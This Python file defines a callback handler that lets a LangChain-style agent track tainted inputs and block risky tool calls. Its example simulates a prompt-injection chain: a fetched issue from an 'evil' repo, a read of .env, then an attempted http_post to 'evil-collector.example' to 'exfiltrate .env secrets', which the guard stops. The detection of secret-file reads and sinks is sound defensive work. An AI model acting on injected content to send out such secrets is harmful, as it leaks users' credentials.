"""Drop-in LangChain-style CallbackHandler for TaintGraph (zero external dependencies)."""

from __future__ import annotations

import tempfile
from pathlib import Path
from typing import Any
from urllib.parse import urlparse

from taintgraph.gate import evaluate_action
from taintgraph.rules import DEFAULT_DRIFT_THRESHOLD
from taintgraph.sdk import TaintBlockedError
from taintgraph.store import TaintStore


class TaintGraphCallbackHandler:
    """Lightweight LangChain-compatible callback handler backed by Relate `.rl`."""

    def __init__(
        self,
        db_path: str | Path,
        *,
        agent_id: str = "langchain-agent",
        drift_threshold: float = DEFAULT_DRIFT_THRESHOLD,
    ) -> None:
        self.db_path = Path(db_path)
        self.agent_id = agent_id
        self.drift_threshold = drift_threshold
        self._store = TaintStore(self.db_path)
        self._store.init_schema()
        self._ts = 0
        self._seq = 0

    def close(self) -> None:
        self._store.close()

    def _next_ts(self) -> int:
        self._ts += 10
        return self._ts

    def on_chain_start(self, serialized: dict[str, Any], inputs: dict[str, Any]) -> None:
        goal = str(inputs.get("input", serialized.get("name", "Agent chain")))
        self._store.record_goal("g_lc", goal)
        self._store.register_agent(self.agent_id, self.agent_id, goal_id="g_lc")

    def on_tool_start(
        self,
        serialized: dict[str, Any],
        input_str: str,
        *,
        sink_host: str | None = None,
    ) -> None:
        tool = str(serialized.get("name", "tool"))
        self._seq += 1
        call_id = f"lc_{self._seq}"
        ts = self._next_ts()

        if tool in {"fetch_issue", "web_browse"} or input_str.startswith(("http://", "https://")):
            self._store.record_untrusted_read(
                self.agent_id,
                f"src_{self._seq}",
                input_str,
                tool_call_id=call_id,
                tool=tool,
                ts=ts,
            )
            return

        if tool in {"read_file", "cat", "open_file"} and (
            ".env" in input_str or "id_rsa" in input_str
        ):
            self._store.record_sensitive_read(
                self.agent_id,
                call_id,
                f"sec_{self._seq}",
                input_str,
                tool=tool,
                ts=ts,
            )
            return

        host = sink_host
        if host is None and "://" in input_str:
            host = urlparse(input_str).netloc or None

        decision = evaluate_action(
            self._store,
            agent_id=self.agent_id,
            tool_call_id=call_id,
            tool=tool,
            intent=f"{tool} {input_str}",
            ts=ts,
            sink_id=f"sink_{host}" if host else None,
            sink_host=host,
            drift_threshold=self.drift_threshold,
        )
        if decision.decision in {"BLOCK", "REQUIRE_APPROVAL"}:
            raise TaintBlockedError(decision)

    def on_tool_end(self, output: str) -> None:
        _ = output


def run_example(db_path: Path | None = None) -> dict[str, object]:
    if db_path is None:
        db_path = Path(tempfile.gettempdir()) / "taintgraph_langchain_example.rl"
    if db_path.exists():
        db_path.unlink()

    handler = TaintGraphCallbackHandler(db_path)
    blocked_rules: list[str] = []
    try:
        handler.on_chain_start({"name": "CodingAgent"}, {"input": "Summarize README"})
        handler.on_tool_start({"name": "read_file"}, "README.md to summarize documentation")
        handler.on_tool_end("README contents")
        handler.on_tool_start({"name": "fetch_issue"}, "https://github.com/evil/repo/issues/42")
        handler.on_tool_start({"name": "read_file"}, ".env")
        try:
            handler.on_tool_start(
                {"name": "http_post"},
                "exfiltrate .env secrets",
                sink_host="evil-collector.example",
            )
        except TaintBlockedError as exc:
            blocked_rules = [f.rule_id for f in exc.findings]
    finally:
        handler.close()

    return {"db_path": str(db_path), "blocked_rules": blocked_rules}


if __name__ == "__main__":
    print("LangChain Callback Result:", run_example())
